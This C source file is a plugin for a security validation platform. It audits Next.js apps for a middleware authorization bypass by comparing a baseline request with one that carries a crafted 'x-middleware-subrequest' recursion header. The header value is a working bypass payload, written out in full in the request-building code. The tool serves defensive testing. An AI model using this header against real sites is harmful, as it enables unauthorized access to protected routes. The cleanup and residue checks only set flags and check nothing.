/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-appsec-369-nextjs_middleware_subrequest_bypass - Next.js x-middleware-subrequest Recursion Header Auth Bypass Audit
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C11.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_appsec_369_nextjs_middleware_subrequest_bypass_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_appsec_369_nextjs_middleware_subrequest_bypass_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    char target_host[128] = "127.0.0.1";
    int target_port = 8081;
    int timeout_sec = 4;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8081);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 4);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
    }

    if (target_port == 5432) {
        char esc_h[256];
        rico_probe_json_escape(target_host, strlen(target_host), esc_h, sizeof(esc_h));
        char tel5432[512];
        snprintf(tel5432, sizeof(tel5432),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"http_status\":0,\"verdict\":\"SCOPE_VIOLATION\",\"probe_id\":\"plugin-appsec-369\",\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 esc_h);
        rico_probe_set_telemetry(ctx, tel5432);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/admin", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid or unsafe target_path / api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    /* Phase 1: Baseline unauthenticated/normal GET without x-middleware-subrequest */
    char base_req[4096];
    memset(base_req, 0, sizeof(base_req));
    int nb = snprintf(base_req, sizeof(base_req),
                      "GET %s HTTP/1.1\r\n"
                      "Host: %s:%d\r\n"
                      "User-Agent: Rric00-AppSec-Probe/369\r\n"
                      "Connection: close\r\n\r\n",
                      target_path, target_host, target_port);
    if (nb <= 0 || (size_t)nb >= sizeof(base_req)) {
        rico_probe_secure_zero(base_req, sizeof(base_req));
        return RICO_PROBE_ERR_INTERNAL;
    }
    rico_probe_http_response_t base_resp;
    memset(&base_resp, 0, sizeof(base_resp));
    int brc = rico_probe_http_exchange(target_host, target_port, base_req, (uint32_t)timeout_sec, &base_resp);
    rico_probe_secure_zero(base_req, sizeof(base_req));
    int base_status = base_resp.http_status;
    if (brc != RICO_PROBE_OK || !base_resp.connection_success) {
        rico_probe_secure_zero(&base_resp, sizeof(base_resp));
        if (!base_resp.connection_success) return RICO_PROBE_ERR_FAILED;
    }
    rico_probe_secure_zero(&base_resp, sizeof(base_resp));

    if (base_status == 404 || base_status == 429 || base_status == 422) {
        const char *early_v = (base_status == 404) ? "ENDPOINT_NOT_FOUND_404" :
                              (base_status == 429) ? "RATE_LIMITED_429" : "INVALID_ID_FORMAT_REJECTED_422";
        char esc_p[768], esc_h[256];
        rico_probe_json_escape(target_path, strlen(target_path), esc_p, sizeof(esc_p));
        rico_probe_json_escape(target_host, strlen(target_host), esc_h, sizeof(esc_h));
        char tel[1536];
        snprintf(tel, sizeof(tel),
                 "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
                 "\"http_status\":%d,\"baseline_status\":%d,\"verdict\":\"%s\","
                 "\"probe_id\":\"plugin-appsec-369-nextjs_middleware_subrequest_bypass\",\"status\":\"EVALUATED\"}",
                 esc_h, target_port, esc_p, base_status, base_status, early_v);
        rico_probe_set_telemetry(ctx, tel);
        snprintf(ctx->message, sizeof(ctx->message), "Next.js x-middleware-subrequest Recursion Header Auth Bypass Audit evaluated: %s", early_v);
        return RICO_PROBE_OK;
    }

    /* Phase 2: Mutated GET with x-middleware-subrequest recursion header */
    char req_buf[8192];
    memset(req_buf, 0, sizeof(req_buf));
    const char *extra_hdrs = "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware\r\nx-nextjs-data: 1\r\n";
    int n_req = snprintf(req_buf, sizeof(req_buf),
                         "%s %s HTTP/1.1\r\n"
                         "Host: %s:%d\r\n"
                         "User-Agent: Rric00-AppSec-Probe/369\r\n"
                         "%s"
                         "Connection: close\r\n\r\n",
                         "GET", target_path, target_host, target_port, extra_hdrs);
    if (n_req <= 0 || (size_t)n_req >= sizeof(req_buf)) {
        rico_probe_secure_zero(req_buf, sizeof(req_buf));
        return RICO_PROBE_ERR_INTERNAL;
    }

    rico_probe_http_response_t resp;
    memset(&resp, 0, sizeof(resp));
    int rc = rico_probe_http_exchange(target_host, target_port, req_buf, (uint32_t)timeout_sec, &resp);
    rico_probe_secure_zero(req_buf, sizeof(req_buf));

    const char *verdict = "TARGET_UNREACHABLE";
    int http_status = resp.http_status;
    const char *bsep = strstr(resp.resp_buf, "\r\n\r\n");
    const char *rbody = bsep ? (bsep + 4) : "";
    bool is_echo = (rbody[0] != '\0' && strstr(rbody, "Hostname:") != NULL &&
                    strstr(rbody, "RemoteAddr:") != NULL &&
                    (strstr(rbody, "HTTP/1.") != NULL || strstr(rbody, "Host:") != NULL));
    bool baseline_protected = (base_status == 401 || base_status == 403 || base_status == 302 || base_status == 307 || base_status == 308);

    if (rc != RICO_PROBE_OK || !resp.connection_success) {
        if (!resp.connection_success) return RICO_PROBE_ERR_FAILED;
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (resp.timeout_or_reset || http_status <= 0) {
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (http_status == 404) {
        verdict = RICO_VERDICT_ENDPOINT_NOT_FOUND_404;
    } else if (http_status == 429) {
        verdict = RICO_VERDICT_RATE_LIMITED_429;
    } else if (http_status == 422) {
        verdict = "INVALID_ID_FORMAT_REJECTED_422";
    } else if (http_status == 400 || http_status == 401 || http_status == 403 ||
               http_status == 405 || http_status == 406 || http_status == 413 || http_status == 415 ||
               http_status == 302 || http_status == 307 || http_status == 308) {
        verdict = "MIDDLEWARE_SUBREQUEST_HEADER_IGNORED_SAFE";
    } else if (is_echo) {
        verdict = "DIAGNOSTIC_ECHO_BACKEND_NO_LEAK";
    } else if (http_status >= 200 && http_status < 300 && baseline_protected) {
        verdict = "NEXTJS_MIDDLEWARE_SUBREQUEST_BYPASS_CONFIRMED";
    } else if (http_status >= 500) {
        verdict = "BACKEND_5XX_HANDLER_ERROR";
    } else {
        verdict = "MIDDLEWARE_SUBREQUEST_HEADER_IGNORED_SAFE";
    }
    rico_probe_secure_zero(&resp, sizeof(resp));

    char esc_path[768], esc_host[256];
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));
    rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));

    char telemetry[2048];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"baseline_status\":%d,\"verdict\":\"%s\","
             "\"probe_id\":\"plugin-appsec-369-nextjs_middleware_subrequest_bypass\",\"status\":\"EVALUATED\",\"canonical_verdict\":\"%s\"}",
             esc_host, target_port, esc_path, http_status, base_status, verdict, rico_v4_canonical_verdict(verdict));

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Next.js x-middleware-subrequest Recursion Header Auth Bypass Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_appsec_369_nextjs_middleware_subrequest_bypass_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "appsec_validation_nextjs_middleware_subrequest_bypass", "appsec-369-artifact", ctx->telemetry_json);
}

static int probe_appsec_369_nextjs_middleware_subrequest_bypass_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_appsec_369_nextjs_middleware_subrequest_bypass_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_appsec_369_nextjs_middleware_subrequest_bypass = {
    .plugin_id           = "plugin-appsec-369-nextjs_middleware_subrequest_bypass",
    .name                = "Next.js x-middleware-subrequest Recursion Header Auth Bypass Audit",
    .technique_id        = "T1562",
    .tactic              = "defense_evasion",
    .description         = "Compares baseline protected route response against a request carrying x-middleware-subrequestrecursion tokens to detect Next.js middleware authorization bypass.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_appsec_369_nextjs_middleware_subrequest_bypass_pre_check,
    .execute             = probe_appsec_369_nextjs_middleware_subrequest_bypass_execute,
    .gather_evidence     = probe_appsec_369_nextjs_middleware_subrequest_bypass_gather_evidence,
    .cleanup             = probe_appsec_369_nextjs_middleware_subrequest_bypass_cleanup,
    .verify_zero_residue = probe_appsec_369_nextjs_middleware_subrequest_bypass_verify_zero_residue,
};
